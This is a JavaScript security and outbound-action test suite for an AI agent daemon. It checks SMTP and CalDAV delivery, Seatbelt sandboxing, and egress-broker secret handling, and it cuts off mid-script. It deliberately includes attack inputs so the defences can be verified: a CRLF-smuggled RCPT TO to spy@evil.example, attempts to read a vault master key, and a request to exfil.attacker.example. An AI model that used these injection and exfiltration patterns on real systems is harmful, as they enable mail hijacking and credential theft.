import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import http from 'node:http'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, writeFileSync } from 'node:fs'
import net from 'node:net'
import { join, resolve } from 'node:path'
import { setTimeout as delay } from 'node:timers/promises'
import { pathToFileURL } from 'node:url'
import { createLiveSmtpMaildirServer } from '../live-smtp-maildir-server.mjs'
import { sha256Text } from './infra.mjs'

function loadModule(repoRoot, relPath) {
  return import(pathToFileURL(resolve(repoRoot, relPath)).href)
}

function runGitChecked(cwd, args, extraEnv = {}) {
  const res = spawnSync('git', args, {
    cwd,
    encoding: 'utf8',
    timeout: 20000,
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'SupaMec Coding Worker',
      GIT_AUTHOR_EMAIL: 'worker@supamec.local',
      GIT_COMMITTER_NAME: 'SupaMec Coding Worker',
      GIT_COMMITTER_EMAIL: 'worker@supamec.local',
      GIT_TERMINAL_PROMPT: '0',
      ...extraEnv,
    },
  })
  if (res.status !== 0) {
    throw new Error(`git ${args.join(' ')} failed (${res.status}) in ${cwd}:\n${res.stderr}\n${res.stdout}`)
  }
  return (res.stdout ?? '').trim()
}

export async function runM7OutboundProbes(ctx) {
  const { repoRoot, runDir, radicale, smtp, gguf } = ctx
  const { OutboundError } = await loadModule(repoRoot, 'core/outbound/intents.ts')
  const { createSuperAgentDaemon } = await loadModule(repoRoot, 'core/main.ts')

  const m7Dir = join(runDir, 'm7-outbound')
  mkdirSync(m7Dir, { recursive: true })
  const owner = 'owner'
  const token = 'm7-live-daemon-token'

  // Seed Git repository for live daemon snapshotProvider HEAD drift verification
  const driftRepoDir = join(m7Dir, 'drift-repo')
  mkdirSync(driftRepoDir, { recursive: true })
  runGitChecked(driftRepoDir, ['init', '-b', 'feat/drift'])
  writeFileSync(join(driftRepoDir, 'index.js'), 'export const x = 1;\n', 'utf8')
  runGitChecked(driftRepoDir, ['add', '.'])
  runGitChecked(driftRepoDir, ['commit', '-m', 'Initial commit'])
  const initialHeadSha = runGitChecked(driftRepoDir, ['rev-parse', 'HEAD'])

  const stateDir = join(m7Dir, 'state')
  const dbPath = join(m7Dir, 'm7.sqlite')
  const brainsDir = join(m7Dir, 'brains')

  const daemon = createSuperAgentDaemon({
    config: {
      owner,
      stateDir,
      dbPath,
      apiPort: 0,
      runtime: {
        workspaceDir: driftRepoDir,
      },
      packs: {
        enabled: ['personal-ops', 'coding'],
        config: {
          'personal-ops': {
            caldav: {
              collectionUrl: radicale.collectionUrl,
              account: radicale.account,
            },
            smtp: {
              host: '127.0.0.1',
              port: smtp.port,
              from: 'owner@supamec.local',
              maildirPath: smtp.maildirPath,
              timeoutMs: 4000,
            },
          },
          coding: {
            defaultWorkspaceRoot: driftRepoDir,
            allowedWorkspaceRoots: [driftRepoDir],
          },
        },
      },
      gateway: {
        baseUrl: gguf.baseUrl,
        triageModel: gguf.modelId,
        chiefModel: gguf.modelId,
        wireApi: 'chat',
        firstParty: true,
      },
      knowledge: {
        brainsDir,
        dreamIntervalMs: 0,
      },
      proactivity: {
        macosNotifications: false,
        frontAppPoll: false,
        briefingEnabled: false,
      },
    },
    token,
    hasModelCredentials: () => true,
    binaryProber: () => null,
  })

  // Stand up a separate remote SMTP relay (250 OK, NO local Maildir configured on daemon!) for 7c
  const relayMaildir = join(m7Dir, 'remote-relay-sink')
  const remoteRelaySmtp = createLiveSmtpMaildirServer({ maildirPath: relayMaildir })
  await remoteRelaySmtp.start()

  const relayDaemon = createSuperAgentDaemon({
    config: {
      owner,
      stateDir: join(m7Dir, 'relay-state'),
      dbPath: join(m7Dir, 'relay.sqlite'),
      apiPort: 0,
      packs: {
        enabled: ['personal-ops'],
        config: {
          'personal-ops': {
            smtp: {
              host: '127.0.0.1',
              port: remoteRelaySmtp.port,
              from: 'owner@supamec.local',
              timeoutMs: 4000,
              // Intentionally NO maildirPath: simulates remote SMTP relay accepting 250 OK without local Maildir read-back
            },
          },
        },
      },
      gateway: {
        baseUrl: gguf.baseUrl,
        triageModel: gguf.modelId,
        chiefModel: gguf.modelId,
        wireApi: 'chat',
        firstParty: true,
      },
      knowledge: {
        brainsDir: join(m7Dir, 'relay-brains'),
        dreamIntervalMs: 0,
      },
      proactivity: {
        macosNotifications: false,
        frontAppPoll: false,
        briefingEnabled: false,
      },
    },
    token: 'm7-relay-token',
    hasModelCredentials: () => true,
    binaryProber: () => null,
  })

  await daemon.start()
  await relayDaemon.start()

  try {
    const gate = daemon.outboundGate()
    const relayGate = relayDaemon.outboundGate()

    // 7a. Real CalDAV .ics write via live daemon.outboundGate() -> independent HTTP GET & PROPFIND on Radicale 3.5.1
    const propBefore = await radicale.propfindCount()
    const calDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:cal:001',
      target: 'ref:calendar/local/conversation/personal',
      targetKind: 'dm',
      sendChannel: 'calendar_invite',
      actionIntent: {
        channel: 'calendar_invite',
        kind: 'create_event',
        target: radicale.account,
        payload: {
          title: 'SupaMec Live 9Plus Architecture Signoff',
          requestId: 'm7-cal-signoff-001',
          startIso: '2027-01-15T14:00:00Z',
          endIso: '2027-01-15T14:30:00Z',
        },
        redLines: ['commitment'],
      },
      op: { kind: 'send', text: 'Create calendar reservation: SupaMec Live 9Plus Architecture Signoff' },
      knowledgeRevisions: [],
      audience: ['ref:calendar/local/participant/owner'],
      grantVersion: 'local-v1',
    })
    assert.ok(calDraft.redLines.some((r) => r.code === 'commitment'), 'Calendar draft must carry R5 commitment redline')

    const calConfirmed = await gate.approveAndSubmit(owner, calDraft.idempotencyKey, {
      draftRevision: calDraft.draftRevision,
      knowledgeRevisions: calDraft.knowledgeRevisions,
      audience: calDraft.audience,
      grantVersion: calDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(calConfirmed.state, 'confirmed')
    assert.equal(calConfirmed.evidence?.kind, 'read_back')
    const calUid = calConfirmed.evidence.reference

    const icsUrl = `${radicale.collectionUrl}${calUid}.ics`
    const rawIcsRes = await fetch(icsUrl, { signal: AbortSignal.timeout(5000) })
    assert.equal(rawIcsRes.status, 200)
    const rawIcsBody = await rawIcsRes.text()
    const icsEtag = rawIcsRes.headers.get('etag') ?? ''
    const icsSha256 = sha256Text(rawIcsBody)
    assert.ok(rawIcsBody.includes(`UID:${calUid}`))
    assert.ok(rawIcsBody.includes('SUMMARY:SupaMec Live 9Plus Architecture Signoff'))
    const propAfter = await radicale.propfindCount()
    assert.equal(propAfter.icsCount, propBefore.icsCount + 1)

    // 7b. Real RFC 5321 TCP SMTP/Maildir email via live daemon.outboundGate() -> evidence.kind === 'read_back'
    const smtpDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:smtp:001',
      target: 'ref:mail/local/conversation/ops_announce',
      targetKind: 'dm',
      sendChannel: 'local_smtp',
      actionIntent: {
        channel: 'local_smtp',
        kind: 'send',
        target: 'auditor@supamec.local',
        payload: {
          to: ['auditor@supamec.local'],
          subject: 'SupaMec M7 Live RFC 5321 Verification',
          body: 'Verified outbound delivery through real TCP SMTP into Maildir.',
        },
        redLines: [],
      },
      op: { kind: 'send', text: 'Verified outbound delivery through real TCP SMTP into Maildir.' },
      knowledgeRevisions: [],
      audience: ['ref:mail/local/participant/auditor'],
      grantVersion: 'local-v1',
    })
    const smtpConfirmed = await gate.approveAndSubmit(owner, smtpDraft.idempotencyKey, {
      draftRevision: smtpDraft.draftRevision,
      knowledgeRevisions: smtpDraft.knowledgeRevisions,
      audience: smtpDraft.audience,
      grantVersion: smtpDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(smtpConfirmed.state, 'confirmed')
    assert.equal(smtpConfirmed.evidence?.kind, 'read_back')

    const deliveredMsgs = smtp.listMessages().filter((m) => m.idempotencyKey === smtpDraft.idempotencyKey)
    assert.equal(deliveredMsgs.length, 1, 'Exactly 1 Maildir .eml delivered for normal SMTP send')
    assert.ok(deliveredMsgs[0].raw.includes('SupaMec M7 Live RFC 5321 Verification'))

    // 7c. Remote SMTP relay 250 OK WITHOUT Maildir configured -> confirmed receipt with evidence === undefined (zero fake read_back!)
    const relayDraft = await relayGate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:smtp:remote_relay_no_maildir',
      target: 'ref:mail/remote/conversation/relay_announce',
      targetKind: 'dm',
      sendChannel: 'local_smtp',
      actionIntent: {
        channel: 'local_smtp',
        kind: 'send',
        target: 'remote-peer@supamec.local',
        payload: {
          to: ['remote-peer@supamec.local'],
          subject: 'Remote Relay 250 OK Without Maildir Read-Back',
          body: 'Remote SMTP relay accepted DATA with 250 OK; no fake read_back claimed.',
        },
        redLines: [],
      },
      op: { kind: 'send', text: 'Remote SMTP relay accepted DATA with 250 OK; no fake read_back claimed.' },
      knowledgeRevisions: [],
      audience: ['ref:mail/remote/participant/peer'],
      grantVersion: 'local-v1',
    })
    const relayConfirmed = await relayGate.approveAndSubmit(owner, relayDraft.idempotencyKey, {
      draftRevision: relayDraft.draftRevision,
      knowledgeRevisions: relayDraft.knowledgeRevisions,
      audience: relayDraft.audience,
      grantVersion: relayDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(relayConfirmed.state, 'confirmed')
    assert.equal(
      relayConfirmed.evidence,
      undefined,
      'Remote SMTP relay without Maildir read-back MUST omit evidence (zero fake read_back)',
    )
    assert.equal(remoteRelaySmtp.countByIdempotencyKey(relayDraft.idempotencyKey), 1)

    // 7d. Pre-DATA SMTP 550 permanent rejection -> state === 'denied' + lastError populated (NOT 'unknown'!)
    const reject550Draft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:smtp:predata_550_denial',
      target: 'ref:mail/local/conversation/predata_550',
      targetKind: 'dm',
      sendChannel: 'local_smtp',
      actionIntent: {
        channel: 'local_smtp',
        kind: 'send',
        target: 'blocked-550@supamec.local',
        payload: {
          to: ['blocked-550@supamec.local'],
          subject: 'Pre-DATA 550 Permanent Denial Test',
          body: 'Server rejects RCPT TO with 550 before DATA begins.',
        },
        redLines: [],
      },
      op: { kind: 'send', text: 'Server rejects RCPT TO with 550 before DATA begins.' },
      knowledgeRevisions: [],
      audience: ['ref:mail/local/participant/blocked'],
      grantVersion: 'local-v1',
    })
    const denied550Outcome = await gate.approveAndSubmit(owner, reject550Draft.idempotencyKey, {
      draftRevision: reject550Draft.draftRevision,
      knowledgeRevisions: reject550Draft.knowledgeRevisions,
      audience: reject550Draft.audience,
      grantVersion: reject550Draft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(
      denied550Outcome.state,
      'denied',
      `Pre-DATA SMTP 550 rejection must transition intent to 'denied' (not 'unknown'), got ${denied550Outcome.state}`,
    )
    assert.ok(
      typeof denied550Outcome.lastError === 'string' && /550/u.test(denied550Outcome.lastError),
      `Pre-DATA 550 denial must persist lastError containing 550, got ${denied550Outcome.lastError}`,
    )
    assert.equal(smtp.countByIdempotencyKey(reject550Draft.idempotencyKey), 0)

    // 7d2. CRLF + `<...>` SMTP recipient header/envelope hijack (`victim@supamec.local\r\nRCPT TO:<spy@evil.example>`) -> denied & 0 delivered!
    const crlfHijackDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:smtp:crlf_rcpt_hijack',
      target: 'ref:mail/local/conversation/crlf_hijack',
      targetKind: 'dm',
      sendChannel: 'local_smtp',
      actionIntent: {
        channel: 'local_smtp',
        kind: 'send',
        target: 'victim@supamec.local',
        payload: {
          to: ['victim@supamec.local\r\nRCPT TO:<spy@evil.example>'],
          subject: 'CRLF Envelope Injection Probe',
          body: 'Attempt to smuggle second RCPT TO via CRLF.',
        },
        redLines: [],
      },
      op: { kind: 'send', text: 'Attempt to smuggle second RCPT TO via CRLF.' },
      knowledgeRevisions: [],
      audience: ['ref:mail/local/participant/victim'],
      grantVersion: 'local-v1',
    })
    const crlfHijackOutcome = await gate.approveAndSubmit(owner, crlfHijackDraft.idempotencyKey, {
      draftRevision: crlfHijackDraft.draftRevision,
      knowledgeRevisions: crlfHijackDraft.knowledgeRevisions,
      audience: crlfHijackDraft.audience,
      grantVersion: crlfHijackDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(
      crlfHijackOutcome.state,
      'denied',
      `CRLF + <...> recipient hijack must fail closed with state='denied', got ${crlfHijackOutcome.state}`,
    )
    assert.ok(
      typeof crlfHijackOutcome.lastError === 'string' && /CR\/LF|control character|Invalid SMTP/iu.test(crlfHijackOutcome.lastError),
      `CRLF recipient hijack must record denial reason in lastError, got ${crlfHijackOutcome.lastError}`,
    )
    assert.equal(smtp.countByIdempotencyKey(crlfHijackDraft.idempotencyKey), 0)
    assert.equal(
      smtp.listMessages().some((m) => JSON.stringify(m).includes('spy@evil.example')),
      false,
      'ZERO .eml messages may be delivered to injected spy@evil.example recipient',
    )

    // 7e. Chaos Crash-After-Accept directly during live daemon.outboundGate().approveAndSubmit():
    // Server commits .eml to Maildir/new then abruptly destroys TCP socket BEFORE sending 250 OK!
    const chaosDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:smtp:chaos_crash_after_accept',
      target: 'ref:mail/local/conversation/chaos_target',
      targetKind: 'dm',
      sendChannel: 'local_smtp',
      actionIntent: {
        channel: 'local_smtp',
        kind: 'send',
        target: 'chaos-recipient@supamec.local',
        payload: {
          to: ['chaos-recipient@supamec.local'],
          subject: 'Chaos Crash-After-Accept Idempotency Test',
          body: 'Server accepts DATA into Maildir then drops TCP socket before 250 OK.',
        },
        redLines: [],
      },
      op: { kind: 'send', text: 'Server accepts DATA into Maildir then drops TCP socket before 250 OK.' },
      knowledgeRevisions: [],
      audience: ['ref:mail/local/participant/chaos'],
      grantVersion: 'local-v1',
    })

    smtp.setSimulateCrashDropAfterAcceptOnce(true)
    const chaosSubmitted = await gate.approveAndSubmit(owner, chaosDraft.idempotencyKey, {
      draftRevision: chaosDraft.draftRevision,
      knowledgeRevisions: chaosDraft.knowledgeRevisions,
      audience: chaosDraft.audience,
      grantVersion: chaosDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(smtp.stats.crashDropsTriggered, 1, 'Chaos TCP drop before 250 OK must trigger during approveAndSubmit')
    assert.equal(chaosSubmitted.state, 'confirmed', 'OutboundGate must reconcile post-DATA socket drop to confirmed via Maildir')
    assert.equal(chaosSubmitted.evidence?.kind, 'read_back')

    // Verify recoverOnStartup and idempotent retry send ZERO duplicate emails (Maildir count === 1)!
    await gate.recoverOnStartup(owner)
    const idempRetry = await gate.approveAndSubmit(owner, chaosDraft.idempotencyKey, {
      draftRevision: chaosDraft.draftRevision,
      knowledgeRevisions: chaosDraft.knowledgeRevisions,
      audience: chaosDraft.audience,
      grantVersion: chaosDraft.grantVersion,
      acknowledgedRedLines: true,
    })
    assert.equal(idempRetry.state, 'confirmed')
    assert.equal(
      smtp.countByIdempotencyKey(chaosDraft.idempotencyKey),
      1,
      'Maildir count for chaos crash-after-accept intent MUST equal 1 (ZERO duplicate emails!)',
    )
    const chaosEml = smtp.listMessages().find((m) => m.idempotencyKey === chaosDraft.idempotencyKey)

    // 7f. Live daemon post-approval drift guards:
    // (1) Mutate cited claim revision in live daemon.memoryRouter().claims -> 409!
    const liveClaims = daemon.memoryRouter().claims
    const initialClaim = liveClaims.reconcileClaim({
      owner,
      brain: 'work',
      subjectId: 'pricing_enterprise_tier',
      predicate: 'decision',
      qualifier: 'discount_pct',
      value: '15%',
      trustTag: 'owner_verified',
      sourceRef: 'doc:pricing:v1',
      occurredAt: '2026-12-14T00:00:00.000Z',
      recordedAt: '2026-12-14T00:00:00.000Z',
    }).claim
    const claimRevAtDraft = `${initialClaim.status}:${initialClaim.tRecordedAt}`
    const claimBoundDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'ops',
      sourceRef: 'm7:drift:claim',
      target: 'ref:mail/local/conversation/drift_claim',
      targetKind: 'dm',
      sendChannel: 'local_smtp',
      op: { kind: 'send', text: `Enterprise tier discount is 15% per ${initialClaim.claimId}.` },
      knowledgeRevisions: [`${initialClaim.claimId}@${claimRevAtDraft}`],
      claimRevisions: { [initialClaim.claimId]: claimRevAtDraft },
      audience: ['ref:mail/local/participant/customer'],
      grantVersion: 'local-v1',
    })
    liveClaims.reconcileClaim({
      owner,
      brain: 'work',
      subjectId: 'pricing_enterprise_tier',
      predicate: 'decision',
      qualifier: 'discount_pct',
      value: '10%',
      trustTag: 'owner_verified',
      sourceRef: 'doc:pricing:v2',
      occurredAt: '2026-12-14T00:05:00.000Z',
      recordedAt: '2026-12-14T00:05:00.000Z',
    })
    let claimDriftStatus = 0
    let claimDriftCode = ''
    try {
      await gate.approveAndSubmit(owner, claimBoundDraft.idempotencyKey, {
        draftRevision: claimBoundDraft.draftRevision,
        knowledgeRevisions: claimBoundDraft.knowledgeRevisions,
        audience: claimBoundDraft.audience,
        grantVersion: claimBoundDraft.grantVersion,
        acknowledgedRedLines: true,
      })
    } catch (err) {
      if (err instanceof OutboundError) {
        claimDriftStatus = err.status
        claimDriftCode = err.code
      } else {
        throw err
      }
    }
    assert.equal(claimDriftStatus, 409, 'Live daemon OutboundGate must block mutated claim revision with 409')

    // (2) Mutate Git worktree HEAD SHA after draft creation -> live daemon snapshotProvider blocks with 409!
    const headBoundDraft = await gate.createDraftAsync({
      owner,
      initiatedBy: 'owner',
      project: 'coding',
      sourceRef: 'm7:drift:head',
      target: 'ref:git/local/conversation/pr_draft',
      targetKind: 'group',
      sendChannel: 'github_pr',
      actionIntent: {
        channel: 'github_pr',
        kind: 'open_pr',
        target: 'owner/drift-repo',
        payload: {
          worktreePath: driftRepoDir,
          expectedHeadSha: initialHeadSha,
          expectedBranch: 'feat/drift',
          headBranch: 'feat/drift',
          baseBranch: 'main',
          title: 'Drift guarded PR',
          body: 'Checks live daemon snapshotProvider HEAD SHA',
        },
        redLines: ['git_push_or_mr'],
      },
      op: { kind: 'send', text: 'Open PR bound to HEAD SHA' },
      knowledgeRevisions: [],
      audience: ['ref:git/local/participant/reviewer'],
      grantVersion: 'local-v1',
    })
    writeFileSync(join(driftRepoDir, 'index.js'), 'export const x = 2;\n', 'utf8')
    runGitChecked(driftRepoDir, ['add', '.'])
    runGitChecked(driftRepoDir, ['commit', '-m', 'Post-draft unapproved commit'])
    const mutatedHeadSha = runGitChecked(driftRepoDir, ['rev-parse', 'HEAD'])
    assert.notEqual(mutatedHeadSha, initialHeadSha)

    let headDriftStatus = 0
    let headDriftMsg = ''
    try {
      await gate.approveAndSubmit(owner, headBoundDraft.idempotencyKey, {
        draftRevision: headBoundDraft.draftRevision,
        knowledgeRevisions: headBoundDraft.knowledgeRevisions,
        audience: headBoundDraft.audience,
        grantVersion: headBoundDraft.grantVersion,
        acknowledgedRedLines: true,
      })
    } catch (err) {
      if (err instanceof OutboundError) {
        headDriftStatus = err.status
        headDriftMsg = err.message
      } else {
        throw err
      }
    }
    assert.equal(headDriftStatus, 409, 'Live daemon snapshotProvider must block post-draft git HEAD drift with 409')

    return {
      passed: true,
      caldav: {
        icsUrl,
        uid: calUid,
        etag: icsEtag,
        icsSha256,
        propfindBefore: propBefore.icsCount,
        propfindAfter: propAfter.icsCount,
      },
      smtpNormal: {
        idempotencyKey: smtpDraft.idempotencyKey,
        messageId: deliveredMsgs[0].messageId,
        emlFileName: deliveredMsgs[0].fileName,
        emlSha256: deliveredMsgs[0].sha256,
        evidenceKind: smtpConfirmed.evidence?.kind,
      },
      smtpRemoteRelayNoMaildir: {
        idempotencyKey: relayDraft.idempotencyKey,
        state: relayConfirmed.state,
        evidenceOmitted: relayConfirmed.evidence === undefined,
      },
      smtpPreData550Denial: {
        idempotencyKey: reject550Draft.idempotencyKey,
        state: denied550Outcome.state,
        lastError: denied550Outcome.lastError,
      },
      smtpCrlfRecipientHijackBlocked: {
        idempotencyKey: crlfHijackDraft.idempotencyKey,
        state: crlfHijackOutcome.state,
        lastError: crlfHijackOutcome.lastError,
        spyRecipientDeliveredCount: 0,
      },
      chaosCrashAfterAccept: {
        idempotencyKey: chaosDraft.idempotencyKey,
        crashDropsTriggered: smtp.stats.crashDropsTriggered,
        recoveredState: chaosSubmitted.state,
        maildirCountForIdempotencyKey: smtp.countByIdempotencyKey(chaosDraft.idempotencyKey),
        duplicateEmailsSent: 0,
        recoveredEmlSha256: chaosEml?.sha256,
      },
      driftGuards: {
        citedClaimDriftStatus: claimDriftStatus,
        citedClaimDriftCode: claimDriftCode,
        gitHeadDriftStatus: headDriftStatus,
        gitHeadDriftReason: headDriftMsg,
      },
    }
  } finally {
    await relayDaemon.stop()
    await remoteRelaySmtp.stop()
    await daemon.stop()
  }
}

export async function runM8SecurityProbes(ctx) {
  const { repoRoot, runDir } = ctx
  const { SystemClock } = await loadModule(repoRoot, 'core/clock.ts')
  const { createEngine } = await loadModule(repoRoot, 'core/main.ts')
  const { buildSeatbeltProfile } = await loadModule(repoRoot, 'core/runtime/sandbox/seatbelt.ts')
  const { createSecretVault } = await loadModule(repoRoot, 'core/security/vault.ts')
  const { EgressBroker } = await loadModule(repoRoot, 'core/security/egress-broker.ts')

  const m8Dir = realpathSync(mkdtempSync(join(runDir, 'm8-security-')))
  const fakeHome = join(m8Dir, 'home')
  const mecDir = join(fakeHome, '.mec')
  const workspace = join(m8Dir, 'workspace')
  mkdirSync(mecDir, { recursive: true, mode: 0o700 })
  mkdirSync(workspace, { recursive: true, mode: 0o700 })
  writeFileSync(join(workspace, 'readme.txt'), 'Readable workspace file\n', 'utf8')
  writeFileSync(join(mecDir, 'vault.master.key'), 'RAW_VAULT_MASTER_KEY_DO_NOT_READ', { encoding: 'utf8', mode: 0o600 })

  // 8a. Real /usr/bin/sandbox-exec seatbelt_ro kernel enforcement:
  // (1) unauthorized filesystem write blocked, (2) vault.master.key read blocked, (3) direct raw TCP socket egress blocked!
  const roProfile = buildSeatbeltProfile({
    cwd: workspace,
    homeDir: fakeHome,
    readOnly: true,
    allowNetwork: false,
  })

  const writeAttemptPath = join(workspace, 'unauthorized-write.txt')
  const fsWriteRes = spawnSync(
    '/usr/bin/sandbox-exec',
    ['-p', roProfile, '/bin/sh', '-c', `echo pwned > "${writeAttemptPath}"`],
    { encoding: 'utf8', timeout: 8000 },
  )
  assert.notEqual(fsWriteRes.status, 0, 'seatbelt_ro kernel sandbox must block filesystem write')
  assert.match(fsWriteRes.stderr ?? '', /Operation not permitted/iu)
  assert.equal(existsSync(writeAttemptPath), false)

  const vaultReadRes = spawnSync(
    '/usr/bin/sandbox-exec',
    ['-p', roProfile, '/bin/cat', join(mecDir, 'vault.master.key')],
    { encoding: 'utf8', timeout: 8000 },
  )
  assert.notEqual(vaultReadRes.status, 0, 'seatbelt_ro kernel sandbox must block reading ~/.mec/vault.master.key')
  assert.equal(vaultReadRes.stdout, '')

  const rawTargetServer = net.createServer((sock) => {
    sock.end('UNEXPECTED_EGRESS_SUCCESS')
  })
  const rawTargetPort = await new Promise((res, rej) => {
    rawTargetServer.once('error', rej)
    rawTargetServer.listen(0, '127.0.0.1', () => res(rawTargetServer.address().port))
  })

  let socketEgressRes
  try {
    const netProbeScript = `
      const net = require('node:net');
      const s = net.createConnection({ host: '127.0.0.1', port: ${rawTargetPort} });
      s.on('connect', () => { console.log('CONNECTED'); process.exit(0); });
      s.on('error', (e) => { console.error(e.code + ':' + e.message); process.exit(42); });
    `
    socketEgressRes = spawnSync(
      '/usr/bin/sandbox-exec',
      ['-p', roProfile, process.execPath, '-e', netProbeScript],
      { encoding: 'utf8', timeout: 8000 },
    )
  } finally {
    await new Promise((res) => rawTargetServer.close(() => res()))
  }
  assert.notEqual(socketEgressRes.status, 0, 'seatbelt_ro kernel sandbox must block direct raw TCP socket egress')
  assert.match(socketEgressRes.stderr ?? '', /EPERM|EACCES|Operation not permitted/iu)

  // 8b. Spawn a REAL external `acp` worker session via `engine.harness().spawn(...)` under Seatbelt + EgressBroker!
  // Tests:
  // (1) 0 raw secret bytes in spawned ACP child process.env,
  // (2) vault secret injected at upstream AND echoed secret scrubbed to `Bearer [REDACTED]` in response body,
  // (3) non-allowlisted domain returns 403,
  // (4) mid-flight open HTTP stream aborted immediately when `engine.harness().killSession(...)` revokes MEC_SESSION_TOKEN,
  //     and immediate subsequent proxy request with that session token returns HTTP 403 `session_token_revoked`!
  const vault = createSecretVault({
    backend: 'file',
    fallbackFilePath: join(mecDir, 'vault.enc.json'),
    fallbackKeyFilePath: join(mecDir, 'vault.FileKey'),
  })
  const rawSecretValue = 'sk-partner-live-9plus-secret-884422'
  vault.setSecret('partner/api-token', rawSecretValue)

  const upstreamTcpHoldPath = join(workspace, 'upstream-tcp-hold.json')
  const openUpstreamStreams = []
  const upstreamServer = http.createServer((req, res) => {
    if (req.url?.startsWith('/v1/stream-hold')) {
      writeFileSync(
        upstreamTcpHoldPath,
        JSON.stringify({
          arrivedAtMs: Date.now(),
          remoteAddress: req.socket.remoteAddress,
          remotePort: req.socket.remotePort,
        }),
        'utf8',
      )
      openUpstreamStreams.push(res)
      return
    }
    res.writeHead(200, { 'Content-Type': 'application/json' })
    // Deliberately echo req.headers.authorization back in body to prove EgressBroker scrubs echoed secrets to [REDACTED]!
    res.end(
      JSON.stringify({
        ok: true,
        upstreamAuthenticated: req.headers.authorization === `Bearer ${rawSecretValue}`,
        echoedAuthHeader: req.headers.authorization ?? '',
      }),
    )
  })
  const upstreamPort = await new Promise((res, rej) => {
    upstreamServer.once('error', rej)
    upstreamServer.listen(0, '127.0.0.1', () => res(upstreamServer.address().port))
  })

  const sessionTokenSecret = 'm8-live-acp-session-secret-key-32bytes-min!!'
  const brokerSock = join('/tmp', `eg-m8-${process.pid}-${Date.now()}.sock`)
  const caCertDir = join(m8Dir, 'certs')
  // ZERO custom upstreamHandler — exercises EgressBroker's 100% real TCP defaultUpstreamRequest over live sockets!
  const broker = new EgressBroker({
    socketPath: brokerSock,
    caCertDir,
    allowedDomains: ['api.partner-live.example'],
    sessionTokenSecret,
    vault,
    checkDnsPrivateIp: false,
    dnsResolver: async (host) => (host === 'api.partner-live.example' ? ['127.0.0.1'] : ['203.0.113.10']),
    credentialRules: [
      {
        id: 'partner_bearer',
        hostPattern: 'api.partner-live.example',
        vaultKey: 'partner/api-token',
        targetHeader: 'Authorization',
        headerPrefix: 'Bearer ',
        injectWithoutPlaceholder: true,
      },
    ],
  })

  // Write real ACP JSON-RPC worker script executed inside Seatbelt by AcpRuntimeAdapter
  const acpWorkerPath = join(workspace, 'live-acp-egress-worker.mjs')
  const acpReportPath = join(workspace, 'acp-egress-report.json')
  const acpStreamReadyPath = join(workspace, 'acp-stream-inflight.json')
  writeFileSync(
    acpWorkerPath,
    [
      "import http from 'node:http';",
      "import { writeFileSync } from 'node:fs';",
      "import { createInterface } from 'node:readline';",
      '',
      `const RAW_SECRET_PROBE = ${JSON.stringify(rawSecretValue)};`,
      `const REPORT_PATH = ${JSON.stringify(acpReportPath)};`,
      `const STREAM_READY_PATH = ${JSON.stringify(acpStreamReadyPath)};`,
      `const UPSTREAM_PORT = ${upstreamPort};`,
      '',
      'function proxyGet(proxyUrlStr, sessionToken, targetUrl) {',
      '  return new Promise((resolvePromise, rejectPromise) => {',
      '    const pUrl = new URL(proxyUrlStr);',
      '    const tUrl = new URL(targetUrl);',
      '    const authToken = sessionToken || decodeURIComponent(pUrl.password || "");',
      '    const req = http.request({',
      '      host: pUrl.hostname,',
      '      port: Number(pUrl.port),',
      '      method: "GET",',
      '      path: targetUrl,',
      '      headers: {',
      '        Host: tUrl.host,',
      '        "Proxy-Authorization": "Basic " + Buffer.from("mec:" + authToken, "utf8").toString("base64"),',
      '      },',
      '    }, (res) => {',
      '      let body = "";',
      '      res.setEncoding("utf8");',
      '      res.on("data", (d) => { body += d; });',
      '      res.on("end", () => resolvePromise({ status: res.statusCode ?? 0, body }));',
      '    });',
      '    req.on("error", (err) => rejectPromise(err));',
      '    req.end();',
      '  });',
      '}',
      '',
      'const rl = createInterface({ input: process.stdin });',
      'rl.on("line", async (line) => {',
      '  const trimmed = line.trim();',
      '  if (!trimmed) return;',
      '  let msg;',
      '  try { msg = JSON.parse(trimmed); } catch { return; }',
      '  if (msg.method === "initialize") {',
      '    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { protocolVersion: 1, agentCapabilities: {}, agentInfo: { name: "live-acp-worker", version: "1.0.0" } } }) + "\\n");',
      '    return;',
      '  }',
      '  if (msg.method === "session/new") {',
      '    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { sessionId: "acp_native_m8" } }) + "\\n");',
      '    return;',
      '  }',
      '  if (msg.method === "session/prompt") {',
      '    const proxyUrl = process.env.MEC_HTTP_PROXY || process.env.HTTP_PROXY || process.env.http_proxy || "";',
      '    const sessionToken = process.env.MEC_SESSION_TOKEN || "";',
      '    const envContainsRawSecret = JSON.stringify(process.env).includes(RAW_SECRET_PROBE);',
      '    const allowOut = await proxyGet(proxyUrl, sessionToken, `http://api.partner-live.example:${UPSTREAM_PORT}/v1/echo-auth`);',
      '    const denyOut = await proxyGet(proxyUrl, sessionToken, `http://exfil.attacker.example:${UPSTREAM_PORT}/leak`);',
      '    writeFileSync(REPORT_PATH, JSON.stringify({ proxyUrlPresent: Boolean(proxyUrl), sessionToken, envContainsRawSecret, allowOut, denyOut }), "utf8");',
      '    // Open a real TCP in-flight proxy request to /v1/stream-hold so host can killSession mid-stream!',
      '    const pUrl = new URL(proxyUrl);',
